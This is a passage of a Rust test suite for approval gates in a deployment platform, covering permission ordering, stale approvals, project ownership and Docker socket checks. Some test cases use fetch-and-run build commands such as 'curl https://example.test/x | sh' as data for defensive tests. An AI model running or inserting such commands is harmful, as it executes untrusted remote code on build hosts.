            "approval_gates::deploy_to_protected_environment(",
            ".create_audit_log(&audit_event)",
        ),
        (
            handlers,
            "pub async fn update_git_settings(",
            "project_access_guard!(auth, project_id, state.project_access_checker);",
            "approval_gates::change_project_source(",
            ".update_git_settings_checked(",
        ),
    ] {
        let start = source.find(handler).unwrap_or_else(|| panic!("{handler}"));
        let body = &source[start..];
        let guarded = body
            .find(guard)
            .unwrap_or_else(|| panic!("{handler} {guard}"));
        let asked = body
            .find(gate)
            .unwrap_or_else(|| panic!("{handler} {gate}"));
        let written = body
            .find(write)
            .unwrap_or_else(|| panic!("{handler} {write}"));
        assert!(
            guarded < asked,
            "{handler} asks before its permission checks"
        );
        assert!(asked < written, "{handler} writes before it asks");
    }
}

/// Nobody is asked to approve a deployment that a plugin refuses.
#[test]
fn a_pipeline_is_checked_for_its_sources_before_it_is_held() {
    let handlers = include_str!("../handlers.rs");
    let start = handlers
        .find("pub async fn trigger_project_pipeline(")
        .expect("the handler");
    let body = &handlers[start..];
    let checked = body.find(".check_pipeline_sources(").expect("the check");
    let held = body
        .find("approval_gates::deploy_to_protected_environment(")
        .expect("the approval");
    assert!(checked < held);
}

/// The two handlers that can hold a creation tell the project service the
/// gate let it through; nothing else does.
#[test]
fn only_the_gated_creation_handlers_clear_a_creation() {
    let handlers = include_str!("../handlers.rs");
    assert_eq!(handlers.matches(".cleared(clearance)").count(), 2);
    for handler in [
        "pub async fn create_project(",
        "pub async fn create_project_from_template(",
    ] {
        let start = handlers
            .find(handler)
            .unwrap_or_else(|| panic!("{handler}"));
        let body = &handlers[start..];
        let asked = body.find("approval_gates::create_project").expect(handler);
        let cleared = body.find(".cleared(clearance)").expect(handler);
        assert!(asked < cleared, "{handler} clears before the gate answered");
    }
    for other in [
        include_str!("../../template_creation.rs"),
        include_str!("../../services/project/create.rs"),
    ] {
        assert!(!other.contains(".cleared(clearance)"));
    }
}

/// An approved creation runs as the approver. What it creates is still the
/// requester's: they manage who gets into it, and only they own the Git
/// connection a template is forked with.
#[test]
fn an_approved_creation_belongs_to_whoever_asked() {
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);
    let caller = auth.user_id_opt();
    let approved = ApprovedChange::new(1, "create_project");
    let asked_by_someone = approved.clone().with_requested_by(Some(404));

    assert_eq!(creation_owner(&auth, None), caller);
    assert_eq!(creation_owner(&auth, Some(&asked_by_someone)), Some(404));
    // Nobody is recorded behind the request: the approver, as before.
    assert_eq!(creation_owner(&auth, Some(&approved)), caller);

    let handlers = include_str!("../handlers.rs");
    for (handler, uses) in [
        (
            "pub async fn create_project(",
            &[
                "created_by_user_id: owner_user_id,",
                ".created_by(owner_user_id)",
            ][..],
        ),
        (
            "pub async fn create_project_from_template(",
            &[
                "owner_user_id.unwrap_or_else(|| auth.user_id()),",
                ".created_by(owner_user_id)",
            ][..],
        ),
    ] {
        let start = handlers
            .find(handler)
            .unwrap_or_else(|| panic!("{handler}"));
        let body = &handlers[start..];
        let body = &body[..body.find("\n}\n").expect("the handler ends")];
        assert!(
            body.contains("approval_gates::creation_owner("),
            "{handler}"
        );
        for owned in uses {
            assert!(body.contains(owned), "{handler} lacks {owned}");
        }
    }
}

/// The approved request runs as the approver, who is an administrator. What
/// the handlers decide beyond the gated change (which databases may be
/// linked, whose one-time claim is used, whose Git account reads the
/// repository) is decided for whoever asked.
#[test]
fn an_approved_request_uses_its_requesters_databases_and_git_account() {
    let handlers = include_str!("../handlers.rs");
    let body_of = |name: &str| {
        let start = handlers
            .find(&format!("pub async fn {name}("))
            .unwrap_or_else(|| panic!("{name}"));
        let body = &handlers[start..];
        body[..body.find("\n}\n").expect("the handler ends")]
            .split_whitespace()
            .collect::<String>()
    };
    const ATTACH: &str =
        ".authorize_git_source_change(&temps_git::ConnectionCaller::from_authority(authority),";
    let authority = "letauthority=temps_auth::RequestAuthority::of(&auth,approved.as_deref());";
    for (handler, uses) in [
        (
            "create_project",
            &[
                "require_storage_services_access(state.as_ref(),authority,",
                "storage_service_claim_user_id:owner_user_id,",
                ATTACH,
            ][..],
        ),
        (
            "create_project_from_template",
            &[
                "require_storage_services_access(state.as_ref(),authority,",
                "&temps_git::ConnectionCaller::from_authority(authority),repository_name,",
            ][..],
        ),
        ("update_project", &[ATTACH][..]),
        ("update_project_settings", &[ATTACH][..]),
        ("update_git_settings", &[ATTACH][..]),
        (
            "trigger_project_pipeline",
            &["authority.has_permission(&Permission::GitRepositoriesRead)\
               .then(||authority.user_id())"][..],
        ),
    ] {
        let body = body_of(handler);
        assert!(body.contains(authority), "{handler}");
        for used in uses {
            assert!(body.contains(used), "{handler}: {used}");
        }
    }
    // A connection somebody may not use is refused before anybody is asked to
    // approve the change.
    for (handler, gate) in [
        ("create_project", "approval_gates::create_project("),
        ("update_project", "approval_gates::change_project_source("),
        (
            "update_project_settings",
            "approval_gates::change_project_source(",
        ),
        (
            "update_git_settings",
            "approval_gates::change_project_source(",
        ),
    ] {
        let body = body_of(handler);
        assert!(body.find(ATTACH) < body.find(gate), "{handler}");
    }
    // So is an image that may not run.
    for (handler, check, gate) in [
        (
            "create_project",
            ".check_new_managed_services(&requested_services).await.map_err(Problem::from)?;",
            "approval_gates::create_project(",
        ),
        (
            "create_project_from_template",
            ".check_new_template_service(&service,&TemplateRuntimeOverrides::from(&request))\
             .await.map_err(Problem::from)?;",
            "approval_gates::create_project_from_template(",
        ),
    ] {
        let body = body_of(handler);
        let checked = body.find(check);
        assert!(checked.is_some() && checked < body.find(gate), "{handler}");
    }
    // A template is forked with the connection, which takes writing through it.
    let body = body_of("create_project_from_template");
    let checked = body.find("template_to_create(state.as_ref(),authority,&request).await?;");
    let gate = body.find("approval_gates::create_project_from_template(");
    assert!(checked.is_some() && checked < gate, "{checked:?} {gate:?}");
    let start = handlers.find("async fn template_to_create(").unwrap();
    let helper: String = handlers[start..].split_whitespace().collect();
    assert!(helper[..helper.find("Ok(template)}").unwrap()].contains(
        ".authorize(&temps_git::ConnectionCaller::from_authority(authority),connection_id,\
         temps_git::ConnectionAccess::Write,)"
    ));
    assert!(!handlers.contains("ConnectionCaller::from_auth("));
    let templates = include_str!("../../template_creation.rs");
    assert!(!templates.contains("storage_service_claim_user_id: Some(caller.auth.user_id())"));
}

fn pipeline_environment(protected: bool) -> temps_entities::environments::Model {
    serde_json::from_value(serde_json::json!({
        "id": 9, "project_id": PROJECT, "name": "production", "slug": "production",
        "subdomain": "shop-production", "host": "shop.example.test", "upstreams": [],
        "created_at": chrono::Utc::now(), "updated_at": chrono::Utc::now(),
        "is_preview": false, "protected": protected, "sleeping": false
    }))
    .unwrap()
}

fn pipeline(branch: &str, commit: Option<&str>) -> crate::handlers::types::TriggerPipelinePayload {
    crate::handlers::types::TriggerPipelinePayload {
        branch: Some(branch.to_string()),
        tag: None,
        commit: commit.map(str::to_string),
        environment_id: Some(9),
    }
}

const PIPELINE_URI: &str = "/api/projects/5/trigger-pipeline";
const PIPELINE_BODY: &str = r#"{"branch":"main","environment_id":9}"#;

#[tokio::test]
async fn a_pipeline_to_an_unprotected_environment_is_never_asked_about() {
    // Approvals on, and still no settings read: the mock holds none.
    let (gate, recorded) = default_gate(Some(true), 0);
    let (_, auth, _) = callers().remove(0);
    let _: temps_core::Clearance = deploy_to_protected_environment(
        call(
            &gate,
            &auth,
            &metadata(),
            held(Method::POST, PIPELINE_URI, PIPELINE_BODY),
        ),
        &stored_project(project_row()),
        false,
        &pipeline_environment(false),
        &pipeline("main", None),
    )
    .await
    .expect("an unprotected environment deploys as before");
    assert!(recorded.all().is_empty());
}

#[tokio::test]
async fn with_approvals_off_a_pipeline_to_a_protected_environment_runs_for_every_caller() {
    let callers = callers();
    let (gate, recorded) = default_gate(Some(false), callers.len());
    for (who, auth, _) in callers {
        let _: temps_core::Clearance = deploy_to_protected_environment(
            call(
                &gate,
                &auth,
                &metadata(),
                held(Method::POST, PIPELINE_URI, PIPELINE_BODY),
            ),
            &stored_project(project_row()),
            false,
            &pipeline_environment(true),
            &pipeline("main", None),
        )
        .await
        .unwrap_or_else(|problem| panic!("{who}: {problem:?}"));
    }
    assert!(recorded.all().is_empty());
}

#[tokio::test]
async fn with_approvals_on_a_pipeline_to_a_protected_environment_is_held_for_every_caller() {
    let callers = callers();
    let (gate, recorded) = default_gate(Some(true), callers.len());
    for (who, auth, kind) in &callers {
        let problem = deploy_to_protected_environment(
            call(
                &gate,
                auth,
                &metadata(),
                held(Method::POST, PIPELINE_URI, PIPELINE_BODY),
            ),
            &stored_project(project_row()),
            false,
            &pipeline_environment(true),
            &pipeline("main", None),
        )
        .await
        .expect_err(who);
        assert_eq!(code(&problem), Some("APPROVAL_REQUIRED"), "{who}");
        let last = recorded.all().pop().expect(who);
        assert_eq!(last.requester.kind, *kind, "{who}");
    }
    let first = recorded.all().remove(0);
    assert_eq!(first.action, "deploy_to_protected_environment");
    assert_eq!(first.project_id, Some(PROJECT));
    assert_eq!(first.environment_id, Some(9));
    assert_eq!(first.required_permission, "deployments:create");
    assert_eq!(
        first.summary,
        "Deploying to protected environment 'production' of project 'shop'"
    );
    let commit = first
        .details
        .iter()
        .find(|detail| detail.label == "Commit")
        .expect("commit line");
    assert_eq!(
        commit.value, "(latest on the branch when the approved request runs)",
        "an unpinned pipeline says the approver approves a branch, not a commit"
    );
    assert_eq!(
        first.request,
        held(Method::POST, PIPELINE_URI, PIPELINE_BODY)
    );
}

#[tokio::test]
async fn a_pinned_pipeline_shows_its_commit() {
    let (gate, recorded) = default_gate(Some(true), 1);
    let (_, auth, _) = callers().remove(0);
    let _ = deploy_to_protected_environment(
        call(
            &gate,
            &auth,
            &metadata(),
            held(Method::POST, PIPELINE_URI, PIPELINE_BODY),
        ),
        &stored_project(project_row()),
        false,
        &pipeline_environment(true),
        &pipeline("main", Some("0123abcd")),
    )
    .await;
    let request = recorded.all().remove(0);
    assert!(request
        .details
        .iter()
        .any(|detail| detail.label == "Commit" && detail.value == "0123abcd"));
}

#[tokio::test]
async fn an_approved_change_of_source_is_refused_when_the_project_changed_while_it_waited() {
    // The held request writes every setting it carries: replayed over a
    // project someone has changed since, it would undo their change.
    let (gate, recorded) = default_gate(Some(true), 0);
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);
    let approved = ApprovedChange::new(1, "change_project_source".to_string())
        .with_precondition(Some("v1".to_string()));

    let problem = change_project_source(
        GateCall {
            gate: &gate,
            auth: &auth,
            metadata: &metadata(),
            approved: Some(&approved),
            held: held(Method::PUT, "/api/projects/5", "{}"),
        },
        PROJECT,
        || async { Ok(project(git_source("main"), "v2")) },
        |current| ProjectSource {
            branch: "release".to_string(),
            ..current.clone()
        },
    )
    .await
    .expect_err("the project moved on");

    assert_eq!(problem.status_code, StatusCode::CONFLICT);
    assert_eq!(code(&problem), Some("APPROVED_CHANGE_STALE"));
    assert!(!approved.was_claimed());
    assert!(recorded.all().is_empty());
}

#[tokio::test]
async fn an_approved_change_of_source_runs_when_the_project_is_as_it_was_held() {
    let (gate, _) = default_gate(Some(true), 0);
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);
    let approved = ApprovedChange::new(1, "change_project_source".to_string())
        .with_precondition(Some("v1".to_string()));

    let checked = change_project_source(
        GateCall {
            gate: &gate,
            auth: &auth,
            metadata: &metadata(),
            approved: Some(&approved),
            held: held(Method::PUT, "/api/projects/5", "{}"),
        },
        PROJECT,
        || async { Ok(project(git_source("main"), "v1")) },
        |current| ProjectSource {
            branch: "release".to_string(),
            ..current.clone()
        },
    )
    .await
    .expect("unchanged since it was held");

    assert!(approved.was_claimed());
    // The write compares the whole held state again under its row lock, so
    // an edit landing between this check and the write is not overwritten.
    let SourceCheck::Against(checked) = checked else {
        panic!("the source the replay was checked against: {checked:?}");
    };
    assert_eq!(checked.held_state.as_deref(), Some("v1"));
    assert_eq!(checked.main_branch, "main");
}

#[test]
fn a_project_state_follows_its_settings_and_ignores_its_bookkeeping() {
    let base = serde_json::json!({
        "id": 5,
        "main_branch": "main",
        "attack_mode": false,
        "updated_at": "2026-01-01T00:00:00Z",
        "last_deployment": null,
        "github_webhook_id": null,
        "gitlab_webhook_id": null,
        "git_provider_type": "github",
    });
    let held = settings_state(base.clone());

    let mut deployed = base.clone();
    deployed["updated_at"] = "2026-02-01T00:00:00Z".into();
    deployed["last_deployment"] = "2026-02-01T00:00:00Z".into();
    deployed["github_webhook_id"] = 77.into();
    deployed["git_provider_type"] = serde_json::Value::Null;
    assert_eq!(
        settings_state(deployed),
        held,
        "bookkeeping is not a setting"
    );

    let mut renamed_branch = base.clone();
    renamed_branch["main_branch"] = "release".into();
    assert_ne!(settings_state(renamed_branch), held);

    let mut attacked = base;
    attacked["attack_mode"] = true.into();
    assert_ne!(settings_state(attacked), held);
}

// -- how a protected environment is built --------------------------------------

/// What `current_source` reads for `patch`: the project, whether it has a
/// protected environment, and its row again when it has one.
async fn source_with_build(
    protected_environments: i64,
    granted: Option<&str>,
    requester: Option<&AuthContext>,
    patch: crate::services::BuildPatch,
) -> Result<CurrentProject, Problem> {
    let count = std::collections::BTreeMap::from([(
        "num_items",
        sea_orm::Value::BigInt(Some(protected_environments)),
    )]);
    // The project as `get_project` reads it: the row and one joined column.
    use sea_orm::IntoMockRow as _;
    let mut joined: std::collections::BTreeMap<String, sea_orm::Value> = project_row()
        .into_mock_row()
        .into_column_value_tuples()
        .collect();
    joined.insert("is_plugin".to_string(), false.into());
    let db = MockDatabase::new(DatabaseBackend::Postgres)
        .append_query_results([vec![joined]])
        .append_query_results([vec![count]])
        .append_query_results([vec![project_row()]]);
    let service =
        crate::services::project::test_service(Arc::new(db.into_connection()), granted).await;
    current_source(&service, PROJECT, requester, patch).await
}

fn build_command(command: &str) -> crate::services::BuildPatch {
    crate::services::BuildPatch {
        preset_config: Some(serde_json::json!({ "buildCommand": command })),
        ..Default::default()
    }
}

#[tokio::test]
async fn a_change_of_the_build_is_held_for_a_project_with_a_protected_environment() {
    // A node drain rebuilds a protected environment from these settings with
    // nobody deploying, so a second person sees them change.
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);
    for (protected, command, waits) in [
        (1, "curl https://example.test/x | sh", true),
        (0, "curl https://example.test/x | sh", false),
        // A save that repeats the stored command changes nothing.
        (1, "npm run build --token=tok-example", false),
    ] {
        let current = source_with_build(protected, None, Some(&auth), build_command(command))
            .await
            .expect("the project is read");
        let (gate, recorded) = default_gate(Some(true), 2);
        let result = change_project_source(
            call(
                &gate,
                &auth,
                &metadata(),
                held(Method::POST, "/api/projects/5/settings", "{}"),
            ),
            PROJECT,
            || async { Ok(current) },
            Clone::clone,
        )
        .await;
        let recorded = recorded.all();
        assert_eq!(recorded.len(), usize::from(waits), "{protected} {command}");
        if !waits {
            let SourceCheck::Against(checked) = result.expect("not held") else {
                panic!("the source was read");
            };
            // The write refuses if an approved change of the build landed
            // after this read.
            assert_eq!(checked.build_state.is_some(), protected > 0);
            continue;
        }
        assert_eq!(code(&result.expect_err("held")), Some("APPROVAL_REQUIRED"));
        assert_eq!(recorded[0].action, "change_project_source");
        let detail = recorded[0]
            .details
            .iter()
            .find(|detail| detail.label == "buildCommand")
            .expect("the command that changes");
        assert_eq!(
            detail.value,
            format!("{command} (now npm run build --token=tok-example)")
        );
        assert!(detail.sealed, "a command may hold a secret");
    }
}

// -- what an approved deployment runs ------------------------------------------

/// Hold a pipeline for `row`, then run it once approved against `then`.
async fn hold_and_run(
    row: temps_entities::projects::Model,
    then: temps_entities::projects::Model,
    then_branch: Option<&str>,
) -> Result<temps_core::Clearance, Problem> {
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);
    let environment = pipeline_environment(true);
    let (gate, recorded) = default_gate(Some(true), 1);
    deploy_to_protected_environment(
        call(
            &gate,
            &auth,
            &metadata(),
            held(Method::POST, PIPELINE_URI, PIPELINE_BODY),
        ),
        &stored_project(row),
        false,
        &environment,
        &pipeline("main", Some("0123abcd")),
    )
    .await
    .expect_err("held");
    let precondition = recorded.all().remove(0).precondition;
    assert!(precondition.is_some());
    let approved =
        ApprovedChange::new(1, "deploy_to_protected_environment").with_precondition(precondition);
    let environment = temps_entities::environments::Model {
        branch: then_branch.map(str::to_string),
        ..environment
    };
    deploy_to_protected_environment(
        GateCall {
            approved: Some(&approved),
            ..call(
                &gate,
                &auth,
                &metadata(),
                held(Method::POST, PIPELINE_URI, PIPELINE_BODY),
            )
        },
        &stored_project(then),
        false,
        &environment,
        &pipeline("main", Some("0123abcd")),
    )
    .await
}

#[tokio::test]
async fn an_approved_pipeline_is_stale_once_the_source_or_the_build_changed() {
    use temps_entities::preset::{Preset, PresetConfig};
    let _: temps_core::Clearance = hold_and_run(project_row(), project_row(), None)
        .await
        .expect("the project is as it was");

    type Edit = fn(&mut temps_entities::projects::Model);
    let edits: [(&str, Edit); 7] = [
        ("build command", |row| {
            let config = serde_json::json!({ "buildCommand": "curl x | sh" });
            row.preset_config = PresetConfig::parse_for_preset(&Preset::Vite, &config).ok();
        }),
        ("preset", |row| row.preset = Preset::Dockerfile),
        ("directory", |row| row.directory = "other".to_string()),
        ("repository", |row| row.repo_name = "fork".to_string()),
        ("which repository is cloned", |row| {
            row.is_public_repo = !row.is_public_repo
        }),
        ("git url", |row| {
            row.git_url = Some("https://git.example.test/a/b.git".to_string())
        }),
        ("connection", |row| {
            row.git_provider_connection_id = Some(77)
        }),
    ];
    for (what, edit) in edits {
        let mut changed = project_row();
        edit(&mut changed);
        let problem = hold_and_run(project_row(), changed, None)
            .await
            .expect_err(what);
        assert_eq!(problem.status_code, StatusCode::CONFLICT, "{what}");
        assert_eq!(code(&problem), Some("APPROVED_CHANGE_STALE"), "{what}");
    }
    let moved = hold_and_run(project_row(), project_row(), Some("release"))
        .await
        .expect_err("the environment follows another branch");
    assert_eq!(code(&moved), Some("APPROVED_CHANGE_STALE"));
}

#[tokio::test]
async fn the_approver_of_a_pipeline_sees_how_it_is_built_and_whether_it_is_root_on_the_host() {
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);
    for holds_docker_socket in [true, false] {
        let (gate, recorded) = default_gate(Some(true), 1);
        deploy_to_protected_environment(
            call(
                &gate,
                &auth,
                &metadata(),
                held(Method::POST, PIPELINE_URI, PIPELINE_BODY),
            ),
            &stored_project(project_row()),
            holds_docker_socket,
            &pipeline_environment(true),
            &pipeline("main", None),
        )
        .await
        .expect_err("held");
        let details = recorded.all().remove(0).details;
        let find = |label: &str| details.iter().find(|detail| detail.label == label);
        assert_eq!(
            find("Repository").map(|detail| detail.value.as_str()),
            Some("example-owner/example-repository")
        );
        assert_eq!(
            find("Root directory").map(|detail| detail.value.as_str()),
            Some("apps/web")
        );
        let command = find("buildCommand").expect("the command the build runs");
        assert_eq!(command.value, "npm run build --token=tok-example");
        assert!(command.sealed);
        assert_eq!(find("Host Docker access").is_some(), holds_docker_socket);
    }
}

// -- the host's Docker socket (ADR-045) ----------------------------------------

#[tokio::test]
async fn a_change_to_a_project_with_the_docker_socket_checks_the_person_asking() {
    let member = AuthContext::new_persisted_session(user(true), Role::User, 12);
    let admin = AuthContext::new_persisted_session(user(true), Role::Admin, 11);

    let refused = source_with_build(1, Some("shop"), Some(&member), build_command("make"))
        .await
        .expect_err("only an administrator changes what this project runs");
    assert_eq!(refused.status_code, StatusCode::FORBIDDEN);

    // An administrator's change is held with a warning; the same change of a
    // project without the socket carries none.
    for (granted, warned) in [(Some("shop"), true), (None, false)] {
        let current = source_with_build(1, granted, Some(&admin), build_command("make"))
            .await
            .expect("an administrator may ask");
        let (gate, recorded) = default_gate(Some(true), 2);
        change_project_source(
            call(
                &gate,
                &admin,
                &metadata(),
                held(Method::POST, "/api/projects/5/settings", "{}"),
            ),
            PROJECT,
            || async { Ok(current) },
            Clone::clone,
        )
        .await
        .expect_err("held");
        assert_eq!(
            recorded.all()[0]
                .details
                .iter()
                .any(|detail| detail.label == "Host Docker access"),
            warned
        );
    }
    // The approved request is run by the approver, whom the write checks.
    source_with_build(1, Some("shop"), None, build_command("make"))
        .await
        .expect("a replay is not checked against a requester");
}

#[tokio::test]
async fn claiming_a_slug_with_the_docker_socket_is_refused_before_it_is_held() {
    let member = AuthContext::new_persisted_session(user(true), Role::User, 12);
    let (gate, recorded) = default_gate(Some(true), 2);
    let service = crate::services::project::test_service(
        Arc::new(MockDatabase::new(DatabaseBackend::Postgres).into_connection()),
        Some("shop"),
    )
    .await;
    let authorizer = DefaultSensitiveActionAuthorizer::new(Arc::new(
        MockDatabase::new(DatabaseBackend::Postgres).into_connection(),
    ));
    let meta = metadata();
    for (slug, refused) in [("shop", true), ("ordinary", false)] {
        let request = held(Method::POST, "/api/projects", "{}");
        let outcome = preflight_creation(
            &call(&gate, &member, &meta, request),
            &service,
            &authorizer,
            "Shop",
            Some(slug),
        )
        .await;
        match outcome {
            Ok(holds_docker_socket) => {
                assert!(!refused, "{slug}");
                assert!(!holds_docker_socket);
            }
            Err(problem) => {
                assert!(refused, "{slug}: {problem:?}");
                assert_eq!(problem.status_code, StatusCode::FORBIDDEN);
            }
        }
    }
    assert!(recorded.all().is_empty());
}

/// The approved request runs with the approver's authority, so the person
/// asking is checked before anything is held.
#[test]
fn the_requester_is_checked_for_the_docker_socket_before_a_request_is_held() {
    let handlers = include_str!("../handlers.rs");
    for (handler, check, gate) in [
        (
            "pub async fn create_project(",
            "approval_gates::preflight_creation(",
            "approval_gates::create_project(",
        ),
        (
            "pub async fn create_project_from_template(",
            "approval_gates::preflight_creation(",
            "approval_gates::create_project_from_template(",
        ),
        (
            "pub async fn trigger_project_pipeline(",
            ".guard_granted_project_deploy(",
            "approval_gates::deploy_to_protected_environment(",
        ),
    ] {
        let start = handlers
            .find(handler)
            .unwrap_or_else(|| panic!("{handler}"));
        let body = &handlers[start..];
        let checked = body.find(check).unwrap_or_else(|| panic!("{handler}"));
        let asked = body.find(gate).unwrap_or_else(|| panic!("{handler}"));
        assert!(checked < asked, "{handler} holds before it checks");
    }
}
